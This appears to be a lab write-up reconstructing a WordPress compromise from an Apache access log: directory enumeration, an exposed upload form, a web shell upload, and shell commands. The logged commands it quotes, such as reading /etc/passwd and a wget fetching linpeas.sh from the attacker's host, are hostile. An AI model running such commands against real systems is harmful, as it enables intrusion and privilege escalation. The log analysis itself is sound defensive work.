# Investigation

## Overview

This phase works through the Apache access log of a WordPress host, filtered three ways: `404` responses, `200` responses and `POST` requests.

Every fact below comes from the four terminal screenshots in this folder, taken on the lab host (`ubuntu@tryhackme`) while reading `/var/log/apache2/access.log`. The log lines are dated `17/Jul/2025`. The log uses the Apache combined format: client address, timestamp, request line, status code, response size, User-Agent.

---

## 1. HTTP 404 responses

Command used:

```bash
cat access.log | grep "404"
```

Every `404` line in the output comes from one client, `203.0.113.66`, inside an eleven second window (`05:21:55` to `05:22:06`). Each line returns `404 273` with the User-Agent `ashadyagent/1.1`.

The requested paths read as a word list rather than a browsing pattern:

`/dev`, `/wp-admin`, `/themes`, `/config`, `/register`, `/core`, `/devtools`, `/wp-includes`, `/db_backup`, `/wp-content`, `/test`, `/debug`, `/old`, `/admin`, `/staging`, `/tmp`, `/adminer`, `/hidden`, `/secret`, `/shell`, `/scripts`, `/admin-panel`, `/login`, `/custom-plugin`, `/file-uploader`, `/uploads`, `/custom-theme`, `/readme`, `/cpanel`, `/vuln-plugin`, `/private`, `/plugins`, `/backup`, `/test-plugin`, `/ajax-handler`, `/logs`, `/debug-log`, `/dashboard`, `/system`, `/wordpress/ajax`

Two details stand out. The requests arrive in a tight burst, and the User-Agent is not a browser.

### Evidence

![404 responses](./access.loggrep404.png)

---

## 2. HTTP 200 responses

Command used:

```bash
cat access.log | grep "200"
```

The output contains two different clients.

A normal administrator, `192.168.1.2`, with an AppleWebKit User-Agent, working inside WordPress:

| Request | Status | Size |
| --- | --- | --- |
| `GET /wp-admin/edit.php` | 200 | 12066 |
| `GET /wp-admin/profile.php` | 200 | 13320 |
| `GET /wp-admin/load-scripts.php` | 200 | 35184 |

The same client that produced the 404 burst, `203.0.113.66`, with `ashadyagent/1.1`:

| Request | Status | Size |
| --- | --- | --- |
| `GET /` | 200 | 3121 |
| `GET /wordpress` | 200 | 10914 |
| `GET /wordpress/wp-content/uploads/` | 200 | 532 |
| `GET /wordpress/wp-content/uploads/upload_form.php` | 200 | 3435 |

The enumeration client found a working upload form sitting inside the WordPress uploads directory.

### Evidence

![200 responses](./access.loggrep200.png)

![200 responses, second view](./accessloggrep200..png)

---

## 3. HTTP POST requests

Command used:

```bash
cat access.log | grep "POST"
```

The output holds four POSTs from the administrator at `192.168.1.2` (`wp-login.php` and `admin-ajax.php`) and one from the enumeration client:

| Time | Client | Request | Status | Size | User-Agent |
| --- | --- | --- | --- | --- | --- |
| `17/Jul/2025:06:09:27` | `203.0.113.66` | `POST /wordpress/wp-content/uploads/upload_form.php?file=shadyshell.php` | 200 | 204 | `curl/8.14.1` |

The filename to be written is in the query string, so the upload target is chosen by the client. The User-Agent changed from `ashadyagent/1.1` to `curl/8.14.1` for this request.

### Evidence

![POST requests](./access.loggreppost.png)

---

## 4. What followed the upload

The same `200` view shows requests to the uploaded file and then to it with a command parameter:

| Request as logged | Status | Size |
| --- | --- | --- |
| `GET /wordpress/wp-content/uploads/shadyshell.php` | 200 | 456 |
| `...&cmd=whoami` | 200 | 10 |
| `...&cmd=id` | 200 | 55 |
| `...&cmd=uname%20-a` | 200 | 111 |
| `...&cmd=ls%20-la%20/home` | 200 | 273 |
| `...&cmd=cat%20/etc/passwd` | 200 | 2174 |
| `...&cmd=wget%20http://203.0.113.66:8000/linpeas.sh` | 200 | 1 |

`cat /etc/passwd` appears twice, at `06:16:38` from `192.168.1.10` and at `06:18:39` from `203.0.113.66`. The log records which address made each request; it does not say whether the two addresses are the same actor.

The `wget` line returned one byte. That is the size of the response, not evidence that the download completed.

---

## 5. Findings

The sequence in this log is a full compromise chain, not a single suspicious request:

1. Content discovery from `203.0.113.66` with a scripted User-Agent, hitting WordPress-adjacent paths that mostly do not exist.
2. Discovery of a reachable upload form under `wp-content/uploads/`.
3. An upload of `shadyshell.php` through that form, performed with `curl`.
4. Command execution through the `cmd` parameter, starting with identity checks (`whoami`, `id`, `uname -a`), then a home directory listing and `/etc/passwd`, then an attempt to pull a privilege escalation script onto the host.

The response sizes support the reading: `whoami` returns 10 bytes, `id` 55, `uname -a` 111, `/etc/passwd` 2174. A shell that answers with output sized to the command is a shell that is executing.

---

## 6. What this log does not show

* It records requests and status codes, not request bodies. The uploaded file's contents, and the password used at any login, are not in this evidence.
* It does not show the shell file on disk, a directory listing, or a file hash. This repository contains no file-system artifact for the upload.
* It does not show how the upload form got there, or whether the administrator session from `192.168.1.2` was legitimate.

Those gaps are what a follow-up would have to close: the file itself, the web server error log, and the rest of the log before `05:21`.

---

## 7. Conclusion

The Apache access log alone was enough to reconstruct the intrusion: enumeration, a discovered upload form, an upload, and command execution. The three filters used here (404, 200, POST) each answer a different question, and the value comes from reading them together rather than in isolation.

The network evidence in `Network-Traffic-Analysis/` and the log evidence in `Log-Based-Detection/` document separate captures, so they do not corroborate this chain. They are kept as parallel exercises.
